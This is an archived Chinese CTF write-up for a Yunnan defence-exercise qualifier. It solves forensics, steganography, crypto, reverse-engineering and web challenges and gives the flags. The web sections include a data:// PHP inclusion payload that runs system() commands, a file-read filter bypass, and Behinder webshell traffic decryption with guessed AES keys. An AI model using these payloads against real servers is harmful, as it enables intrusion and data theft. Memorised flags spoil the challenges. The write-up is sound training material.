---
title: 云南护网初赛
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/12/12/yun-nan-hu-wang-chu-sai
published_at: '2026-12-12'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: 云南护网初赛 login_ghost 10.0.0.88 - - [15/Sep…
license: 版权归原作者所有
content_hash: sha256:7d639c1b9703a39dd8b12018c1067f6f0cf90465cc7a277ea2fa1861201d0108
---

> **原文标题**：云南护网初赛
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/12/12/yun-nan-hu-wang-chu-sai>
> **发布日期**：2026-12-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年12月12日2026年12月12日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# 云南护网初赛

## login_ghost

![image-20261205153719053](./images/02.webp)

10.0.0.88 – – [15/Sep/2026:11:01:22 +0800] “GET /api/login?username=admin&password=flag%7Bxp4th_bl1nd_1nj3ct10n_succ3ss%7D HTTP/1.1” 200 1024 “-” “python-requests/2.31.0” 45ms

```bash
flag{xp4th_bl1nd_1nj3ct10n_succ3ss}
```

## landscape

图片隐写，提取R,G，B的数据，正则匹配即可。

```python
import zipfile, re
zipfile.ZipFile(r"C:\Users\Tian\Downloads\landscape.zip").extractall(".")
bmp = open("landscape.bmp", "rb").read()
off = int.from_bytes(bmp[10:14], "little")          # 54
px  = bmp[off:]
bits = [(px[i+c] & 1) for i in range(0, len(px)-2, 3) for c in (2,1,0)]   # B,G,R
by   = bytes(int("".join(map(str, bits[i:i+8])), 2) for i in range(0, len(bits)//8*8, 8))
print(re.search(rb"flag\{[0-9a-fA-F-]{36}\}", by).group().decode())
```

![image-20261205160741229](./images/03.webp)

## web_phantom

解压是流量包

通过特征分析发现是冰蝎

因为冰蝎默认马名就叫 conn.jsp

那接下来只需要提取conn.jsp的流量即可。

![image-20261205175201711](./images/04.webp)

把data复制下来

```bash
kbiJBXdhYau/8hEeEvxfkMUBzfA8wvQslgzp2BNUp0k=
```

到cybercheif离线版解密，AES密钥是要自己去碰撞得到的，此前我做了字典收集：

一般默认是e45e329feb5d925b，但不过这道题是：

```bash
3c6e0b8a9c15224a
```

![image-20261205181252429](./images/05.webp)

往下翻找;

```bash
zfVxxOwO1tUrcSFDV/OzVHtBphap7ELPiYK3WqTdVLE=
```

![image-20261205181734694](./images/06.webp)

![image-20261205181756762](./images/07.webp)

找到关键

![image-20261205181938939](./images/08.webp)

![image-20261205181930117](./images/09.webp)

![image-20261205182012840](./images/10.webp)

![image-20261205182006317](./images/11.webp)

```bash
flag{g0dz1lla_tr4ffic_d3crypt3d}
```

## ncoding_ladder

![image-20261205162550710](./images/12.webp)

```bash
flag%7Benc0d3rs_4r3_n0t_crypt0%7D
```

flag{enc0d3rs_4r3_n0t_crypt0}

## fl_echo

使用为协议可以读取源码

![image-20261205163705387](./images/13.webp)

```bash
PD9waHAKZGVjbGFyZShzdHJpY3RfdHlwZXM9MSk7CgokZG9jID0gKHN0cmluZykoJF9HRVRbJ2RvYyddID8/ICd3ZWxjb21lJyk7Cj8+PCFkb2N0eXBlIGh0bWw+CjxodG1sIGxhbmc9InpoLUNOIj4KPGhlYWQ+CiAgPG1ldGEgY2hhcnNldD0idXRmLTgiPgogIDx0aXRsZT5Ob3J0aGJyaWRnZSBLbm93bGVkZ2UgRGVzazwvdGl0bGU+CiAgPGxpbmsgcmVsPSJzdHlsZXNoZWV0IiBocmVmPSIvYXNzZXRzL3N0eWxlLmNzcyI+CjwvaGVhZD4KPGJvZHk+CiAgPGhlYWRlcj4KICAgIDxzdHJvbmc+Tm9ydGhicmlkZ2UgS25vd2xlZGdlIERlc2s8L3N0cm9uZz4KICAgIDxuYXY+CiAgICAgIDxhIGhyZWY9Ii8/ZG9jPXdlbGNvbWUiPuasoui/jumhtTwvYT4KICAgICAgPGEgaHJlZj0iLz9kb2M9aGVscCI+5biu5YqpPC9hPgogICAgICA8YSBocmVmPSIvP2RvYz1jaGFuZ2Vsb2ciPuabtOaWsOiusOW9lTwvYT4KICAgIDwvbmF2PgogIDwvaGVhZGVyPgogIDxtYWluIGNsYXNzPSJjYXJkIj4KICAgIDxwIGNsYXNzPSJleWVicm93Ij5JTlRFUk5BTCBET0NVTUVOVCBSRU5ERVJFUjwvcD4KICAgIDxoMT7mlofmoaPkuK3lv4M8L2gxPgogICAgPHNlY3Rpb24gY2xhc3M9ImNvbnRlbnQiPgogICAgICA8P3BocAogICAgICBvYl9zdGFydCgpOwogICAgICAkaW5jbHVkZWQgPSBAaW5jbHVkZSgkZG9jIC4gJy5waHAnKTsKICAgICAgJHJlbmRlcmVkID0gb2JfZ2V0X2NsZWFuKCk7CiAgICAgIGlmICgkaW5jbHVkZWQgPT09IGZhbHNlKSB7CiAgICAgICAgICBlY2hvICc8cCBjbGFzcz0ibXV0ZWQiPuaWh+aho+S4jeWtmOWcqO+8jOivt+i/lOWbnuWvvOiIqumHjeaWsOmAieaLqeOAgjwvcD4nOwogICAgICB9IGVsc2UgewogICAgICAgICAgZWNobyAkcmVuZGVyZWQ7CiAgICAgIH0KICAgICAgPz4KICAgIDwvc2VjdGlvbj4KICA8L21haW4+CjwvYm9keT4KPC9odG1sPg==
```

```bash
<?php
declare(strict_types=1);

$doc = (string)($_GET['doc'] ?? 'welcome');
?><!doctype html>
<html lang="zh-CN">
<head>
  <meta charset="utf-8">
  <title>Northbridge Knowledge Desk</title>
  <link rel="stylesheet" href="/assets/style.css">
</head>
<body>
  <header>
    <strong>Northbridge Knowledge Desk</strong>
    <nav>
      <a href="/?doc=welcome">欢迎页</a>
      <a href="/?doc=help">帮助</a>
      <a href="/?doc=changelog">更新记录</a>
    </nav>
  </header>
  <main class="card">
    <p class="eyebrow">INTERNAL DOCUMENT RENDERER</p>
    <h1>文档中心</h1>
    <section class="content">
      <?php
      ob_start();
      $included = @include($doc . '.php');
      $rendered = ob_get_clean();
      if ($included === false) {
          echo '<p class="muted">文档不存在，请返回导航重新选择。</p>';
      } else {
          echo $rendered;
      }
      ?>
    </section>
  </main>
</body>
</html>
```

发现代码可以任意包含;

?doc=data:,&c=

url编码：

```bash
/?doc=data%3A%2C%3C%3Fphp%20system(%24_GET%5B0%5D)%3B%3F%3E&0=cat%20/fla
```

![image-20261205164430712](./images/14.webp)

```bash
flag{1k92hol7eaouf85eop5fmbq9k4fp13pr}
```

## AIES

先用 `key_tea = b'0123456789abcdef'` 进行 TEA 解密，每轮先更新 `v1`，再更新 `v0`，`s = DELTA*32` 在 32 轮内递减）

之后用 h5py 和 numpy 手动完成模型前向传播（：`Dense(256,relu) → Dense(256,relu) → Dense(256,softmax)`

对 CSV 的 10 列特征做 **z-score 标准化**，然后取 argmax

用 AES-ECB 解密，去掉 PKCS#7 padding，再做 hex 解码

最终解题脚本：

```bash
import csv
import h5py
import numpy as np
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
HERE = __file__.rsplit("\\", 1)[0]
MODEL = HERE + r"\aes_key_prediction_model.h5"
DATA = HERE + r"\aes_keydata.csv"
# task.py 中 print 出来的最终密文
CIPHERTEXT = (
    "9de1c0a075e3c5c55465ae7345b0cf40914cd02241ba15d3a4209bbfabded19e"
    "aaa2bfa601ef6f67ca7d9156cc4ed60ab6a2824c75f359804b4cf0a16b6a2cf4"
    "fcb10bf9138c019542ead4cc25ee02a71b28ec9d0114f869f2815508c6022538"
    "1a49ef9890db1ccc040fa1e4dfb92c2e311236c9082b0ecedd00750093c23b08"
    "0bb818e8345cf49a7e089ba0accd21cef88249a6d68f8fff4c1301bd00c22d8e"
)
TEA_KEY = b"0123456789abcdef"
DELTA = 0x9E3779B9
# TEA 解密
def tea_decrypt_block(v0, v1, k):
    k0, k1, k2, k3 = k
    s = (DELTA * 32) & 0xFFFFFFFF
    for _ in range(32):
        v1 = (v1 - ((((v0 << 4) + k2) & 0xFFFFFFFF) ^ (v0 + s) ^ ((v0 >> 5) + k3))) & 0xFFFFFFFF
        v0 = (v0 - ((((v1 << 4) + k0) & 0xFFFFFFFF) ^ (v1 + s) ^ ((v1 >> 5) + k1))) & 0xFFFFFFFF
        s = (s - DELTA) & 0xFFFFFFFF
    return v0, v1
def tea_decrypt(data: bytes, key: bytes) -> bytes:
    k = [int.from_bytes(key[i:i + 4], "big") for i in range(0, 16, 4)]
    out = bytearray()
    for i in range(0, len(data), 8):
        v0 = int.from_bytes(data[i:i + 4], "big")
        v1 = int.from_bytes(data[i + 4:i + 8], "big")
        a, b = tea_decrypt_block(v0, v1, k)
        out += a.to_bytes(4, "big") + b.to_bytes(4, "big")
    return bytes(out)
# 从 h5 模型预测 16 字节 AES key
def load_weights(path):
    with h5py.File(path, "r") as f:
        g = "model_weights/{0}/sequential/{0}/"
        W1 = f[g.format("dense") + "kernel"][()].astype(np.float64)
        b1 = f[g.format("dense") + "bias"][()].astype(np.float64)
        W2 = f[g.format("dense_1") + "kernel"][()].astype(np.float64)
        b2 = f[g.format("dense_1") + "bias"][()].astype(np.float64)
        W3 = f[g.format("dense_2") + "kernel"][()].astype(np.float64)
        b3 = f[g.format("dense_2") + "bias"][()].astype(np.float64)
    return (W1, b1), (W2, b2), (W3, b3)
def forward(X, layers):
    #Sequential: Dense(256,relu) -> Dropout -> Dense(256,relu) -> Dropout -> Dense(256,softmax)
    (W1, b1), (W2, b2), (W3, b3) = layers
    h = np.maximum(X @ W1 + b1, 0.0)
    h = np.maximum(h @ W2 + b2, 0.0)
    z = h @ W3 + b3
    z -= z.max(axis=-1, keepdims=True)
    e = np.exp(z)
    return e / e.sum(axis=-1, keepdims=True)
def load_features(path):
    rows = []
    with open(path, newline="") as fh:
        r = csv.reader(fh)
        next(r)  # header: feature_1..feature_10,key_byte
        for line in r:
            if not any(c.strip() for c in line):
                continue
            rows.append([float(c) for c in line[:10]])
    return np.array(rows, dtype=np.float64)
def predict_key():
    layers = load_weights(MODEL)
    X = load_features(DATA)

    X = (X - X.mean(axis=0)) / (X.std(axis=0) + 1e-12)
    probs = forward(X, layers)
    idx = probs.argmax(axis=1)          # 256 类 softmax -> 直接就是字节值 0..255
    return bytes(int(i) & 0xFF for i in idx), probs
#AES-ECB 解密和hex 反解
def decrypt_flag(key: bytes) -> str:
    aes_ct = bytes.fromhex(tea_decrypt(bytes.fromhex(CIPHERTEXT), TEA_KEY).decode())
    pt = unpad(AES.new(key, AES.MODE_ECB).decrypt(aes_ct), 16)
    return bytes.fromhex(pt.decode()).decode()
if __name__ == "__main__":
    key, probs = predict_key()
    print("FLAG:", decrypt_flag(key))
```

## crazyencode

apk，jadx 打开，就那么几个类，代码在 classes4.dex 里。

MainActivity 挂了 native：

![image-20261205185750113](./images/15.webp)

```
static {
    System.loadLibrary("crazyencode");
}

public native int eencode(byte[] bArr, int i);

public native String stringFromJNI();
```

onClick 在同一个文件里，jadx 直接内联成匿名类了：

```
String s = et_text.getText().toString();
int length = s.length();
if (length != 16) {
    Toast.makeText(MainActivity.this, "length wrong", 1).show();
    return;
}
byte[] s_encode = encode.en(s);
int check = MainActivity.this.eencode(s_encode, length);
```

长度必须 16，先过 `encode.en()`，再丢给 native 判。

encode 是明文 RC5：

```
private static final int P = -1209970333;
private static final int Q = -1640531527;
private static final int R = 12;
private static final int T = 26;
private static final int W = 32;

public static byte[] en(String args) {
    encode rc5 = new encode();
    byte[] key = new byte[16];
    Arrays.fill(key, (byte) 34);
    rc5.keyExpansion(key);
    byte[] ciphertext = rc5.encrypt(args.getBytes());
    System.out.println("Encrypted: " + bytesToHex(ciphertext));
    return ciphertext;
}
```

![image-20261205185800440](./images/16.webp)

key 写死 0x22，大端，16 字节进 16 字节出。这个类里 decrypt 也带着，后面能直接拿来用。

jadx 到这就没了，eencode 点进去就一行声明。

so 用 python 读，先看导出：

```
from elftools.elf.elffile import ELFFile
e = ELFFile(open("libcrazyencode.so", "rb"))
for s in e.get_section_by_name(".dynsym").iter_symbols():
    if s.name.startswith("Java_") or s.name == "JNI_OnLoad":
        print(hex(s["st_value"]), s.name)
```

```
0x22460 Java_com_dex_crazyencode_MainActivity_eencode
0x222b0 JNI_OnLoad
```

0x22460 是假的，里面是 btea，6 个 word，delta 改成 0x9E371111，逆出来是乱码。别顺着它走。

真身看 JNI_OnLoad 里的 RegisterNatives，表在 .data.rel.ro:0x472a0，指针是重定位填的，静态看全是 0，得解析 .rela.dyn：

```
rela = e.get_section_by_name(".rela.dyn")
dynsym = e.get_section_by_name(".dynsym")
for r in rela.iter_relocations():
    if 0x472a0 <= r["r_offset"] < 0x472a0 + 48:
        sym = dynsym.get_symbol(r["r_info_sym"]) if r["r_info_sym"] else None
        print(r["r_offset"] % 24, sym["st_value"] + r["r_addend"] if sym else r["r_addend"])
```

```
[0] name = 'stringFromJNI'
    sig  = '()Ljava/lang/String;'
    fn   = 0x21f50
[1] name = 'eencode'
    sig  = '([BI)I'
    fn   = 0x220c0
```

真的 eencode 是 0x220c0:

```
memset(buf, 0, 128);
memcpy(&exp, .rodata + 0x14920, 32);
GetByteArrayRegion(env, arr, 0, len, buf);   // len = 16
sub_1F110(buf + 0,  0);
sub_1F110(buf + 16, 1);
for (i = 0; i < len * 2; i++)
    if (buf[i] != exp[i]) return 0;
return 1;
```

只要 16 字节，第二块是 memset 出来的 0，所以 32 字节里后 16 个是拿全零去算的。

.rodata:0x14920：

```
adf99886d27828f7ee4391c5ad326633 f96830c06838d06038d06060d2606160
```

sub_1F110（0x21d70）是纯 xor，先拿 idx 异或出 16 字节 key 表：

```
6a 24 35 23 ca 4b 21 35 1a 8d 91 9a 2c c2 92 07
```

然后 4 个 dword 各自按字节 `xor (j | j<<j | key[15-((i+j)&0xf)] | 4)`，最后整个 dword 再 `xor ~idx`。

逆回去：

```
import struct
M = 0xFFFFFFFF
EXPECT = bytes.fromhex("adf99886d27828f7ee4391c5ad326633"
                       "f96830c06838d06038d06060d2606160")
K = [0x6a,0x24,0x35,0x23,0xca,0x4b,0x21,0x35,0x1a,0x8d,0x91,0x9a,0x2c,0xc2,0x92,0x07]

def invert(block, idx):
    kb = [(idx ^ k) & 0xFF for k in K]
    out = bytearray(block)
    for i in range(4):
        t = (struct.unpack('<I', block[4*i:4*i+4])[0] ^ ((~idx) & M)) & M
        tb = bytearray(struct.pack('<I', t))
        for j in range(4):
            tb[j] ^= ((j | (j << j)) | kb[15-((i+j) & 0xF)] | 4) & 0xFF
        out[4*i:4*i+4] = struct.pack('<I', (struct.unpack('<I', bytes(tb))[0] ^ idx) & M)
    return bytes(out)

assert invert(EXPECT[16:], 1) == bytes(16)
print(invert(EXPECT[:16], 0).hex())
```

```
5591a946bb40f997d793f0a57e520653
```

后 16 字节逆出来必须是全 0，对不上就是 key 表抄错了。

拿到密文以后不用自己写 RC5，jadx 反编译出来的 encode 是纯 java，去掉 package 直接编译，用它的 decrypt：

```
public class Main {
    static byte[] hex(String s) {
        byte[] b = new byte[s.length() / 2];
        for (int i = 0; i < b.length; i++) b[i] = (byte) Integer.parseInt(s.substring(i*2, i*2+2), 16);
        return b;
    }

    public static void main(String[] a) {
        encode rc5 = new encode();
        byte[] key = new byte[16];
        java.util.Arrays.fill(key, (byte) 34);
        rc5.keyExpansion(key);
        System.out.println("FLAG: " + new String(rc5.decrypt(hex("5591a946bb40f997d793f0a57e520653"))));
    }
}
```

```
javac -encoding UTF-8 encode.java Main.java
java Main
FLAG: flag{52a81bHvEf}
```

```
flag{52a81bHvEf}
```

## HUNTER

触发报错，能看到一点源码：

![image-20261205165739613](./images/17.webp)

```bash
 if "/flag" in file or "app.py" in file:
            raise PermissionError
```

把flag这个字符过滤掉了

![image-20261205170624959](./images/18.webp)

存在任意文件读取

但是读取flag会弹出调试界面：

```bash
HTTP/1.1 500 INTERNAL SERVER ERROR
Server: Werkzeug/3.0.6 Python/3.8.12
Date: Sat, 05 Dec 2026 09:08:48 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 14431

<!doctype html>
<html lang=en>
  <head>
    <title>PermissionError
 // Werkzeug Debugger</title>
    <link rel="stylesheet" href="?__debugger__=yes&amp;cmd=resource&amp;f=style.css">
    <link rel="shortcut icon"
        href="?__debugger__=yes&amp;cmd=resource&amp;f=console.png">
    <script src="?__debugger__=yes&amp;cmd=resource&amp;f=debugger.js"></script>
    <script>
      var CONSOLE_MODE = false,
          EVALEX = false,
          EVALEX_TRUSTED = false,
          SECRET = "RjEon7gM87zyKl9fRdNw";
    </script>
  </head>
  <body style="background-color: #fff">
    <div class="debugger">
<h1>PermissionError</h1>
<div class="detail">
  <p class="errormsg">PermissionError
</p>
</div>
<h2 class="traceback">Traceback <em>(most recent call last)</em></h2>
<div class="traceback">
  <h3></h3>
  <ul><li><div class="frame" id="frame-140416788698496">
  <h4>File <cite class="filename">"/app/app.py"</cite>,
      line <em class="line">54</em>,
      in <code class="function">view
```

- During handling of the above exception, another exception occurred:
- #### File "/usr/local/lib/python3.8/site-packages/flask/app.py", line *1498*, in `__call__`

  ```
      ) -> cabc.Iterable[bytes]:
  ```

  ```
          """The WSGI server calls the Flask application object as the
  ```

  ```
          WSGI application. This calls :meth:`wsgi_app`, which can be
  ```

  ```
          wrapped to apply middleware.
  ```

  ```
          """
  ```

  ```
          return self.wsgi_app(environ, start_response)
  ```
- #### File "/usr/local/lib/python3.8/site-packages/flask/app.py", line *1476*, in `wsgi_app`

  ```
              try:
  ```

  ```
                  ctx.push()
  ```

  ```
                  response = self.full_dispatch_request()
  ```

  ```
              except Exception as e:
  ```

  ```
                  error = e
  ```

  ```
                  response = self.handle_exception(e)
  ```

  ```
              except:  # noqa: B001
  ```

  ```
                  error = sys.exc_info()[1]
  ```

  ```
                  raise
  ```

  ```
              return response(environ, start_response)
  ```

  ```
          finally:
  ```
- #### File "/usr/local/lib/python3.8/site-packages/flask/app.py", line *1473*, in `wsgi_app`

  ```
          ctx = self.request_context(environ)
  ```

  ```
          error: BaseException | None = None
  ```

  ```
          try:
  ```

  ```
              try:
  ```

  ```
                  ctx.push()
  ```

  ```
                  response = self.full_dispatch_request()
  ```

  ```
              except Exception as e:
  ```

  ```
                  error = e
  ```

  ```
                  response = self.handle_exception(e)
  ```

  ```
              except:  # noqa: B001
  ```

  ```
                  error = sys.exc_info()[1]
  ```
- #### File "/usr/local/lib/python3.8/site-packages/flask/app.py", line *882*, in `full_dispatch_request`

  ```
              request_started.send(self, _async_wrapper=self.ensure_sync)
  ```

  ```
              rv = self.preprocess_request()
  ```

  ```
              if rv is None:
  ```

  ```
                  rv = self.dispatch_request()
  ```

  ```
          except Exception as e:
  ```

  ```
              rv = self.handle_user_exception(e)
  ```

  ```
          return self.finalize_request(rv)
  ```

  ```

  ```

  ```
      def finalize_request(
  ```

  ```
          self,
  ```

  ```
          rv: ft.ResponseReturnValue | HTTPException,
  ```
- #### File "/usr/local/lib/python3.8/site-packages/flask/app.py", line *880*, in `full_dispatch_request`

  ```

  ```

  ```
          try:
  ```

  ```
              request_started.send(self, _async_wrapper=self.ensure_sync)
  ```

  ```
              rv = self.preprocess_request()
  ```

  ```
              if rv is None:
  ```

  ```
                  rv = self.dispatch_request()
  ```

  ```
          except Exception as e:
  ```

  ```
              rv = self.handle_user_exception(e)
  ```

  ```
          return self.finalize_request(rv)
  ```

  ```

  ```

  ```
      def finalize_request(
  ```
- #### File "/usr/local/lib/python3.8/site-packages/flask/app.py", line *865*, in `dispatch_request`

  ```
              and req.method == "OPTIONS"
  ```

  ```
          ):
  ```

  ```
              return self.make_default_options_response()
  ```

  ```
          # otherwise dispatch to the handler for that endpoint
  ```

  ```
          view_args: dict[str, t.Any] = req.view_args  # type: ignore[assignment]
  ```

  ```
          return self.ensure_sync(self.view_functions[rule.endpoint])(**view_args)  # type: ignore[no-any-return]
  ```

  ```

  ```

  ```
      def full_dispatch_request(self) -> Response:
  ```

  ```
          """Dispatches the request and on top of that performs request
  ```

  ```
          pre and postprocessing as well as HTTP exception catching and
  ```

  ```
          error handling.
  ```
- #### File "/app/app.py", line *78*, in `view`

  ```
                                         files=files,
  ```

  ```
                                         mood="normal",
  ```

  ```
                                         comment="这里似乎没有你要找的东西呢")
  ```

  ```

  ```

  ```
      except Exception:
  ```

  ```
          raise PermissionError
  ```

  ```

  ```

  ```
  if (__name__ == "__main__"):
  ```

  ```
      app.run("0.0.0.0", 5000, debug=True)
  ```

  > PermissionError

This is the Copy/Paste friendly version of the traceback.

Traceback (most recent call last):
File "/app/app.py", line 54, in view
raise PermissionError
PermissionError
During handling of the above exception, another exception occurred:
Traceback (most recent call last):
File "/usr/local/lib/python3.8/site-packages/flask/app.py", line 1498, in __call__
return self.wsgi_app(environ, start_response)
File "/usr/local/lib/python3.8/site-packages/flask/app.py", line 1476, in wsgi_app
response = self.handle_exception(e)
File "/usr/local/lib/python3.8/site-packages/flask/app.py", line 1473, in wsgi_app
response = self.full_dispatch_request()
File "/usr/local/lib/python3.8/site-packages/flask/app.py", line 882, in full_dispatch_request
rv = self.handle_user_exception(e)
File "/usr/local/lib/python3.8/site-packages/flask/app.py", line 880, in full_dispatch_request
rv = self.dispatch_request()
File "/usr/local/lib/python3.8/site-packages/flask/app.py", line 865, in dispatch_request
return self.ensure_sync(self.view_functions[rule.endpoint])(**view_args) # type: ignore[no-any-return]
File "/app/app.py", line 78, in view
raise PermissionError
PermissionError

The debugger caught an exception in your WSGI application. You can now
look at the traceback which led to the error.
If you enable JavaScript you can also use additional features such as code
execution (if the evalex feature is enabled), automatic pasting of the
exceptions and much more.

Brought to you by **DON'T PANIC**, your
friendly Werkzeug powered traceback interpreter.
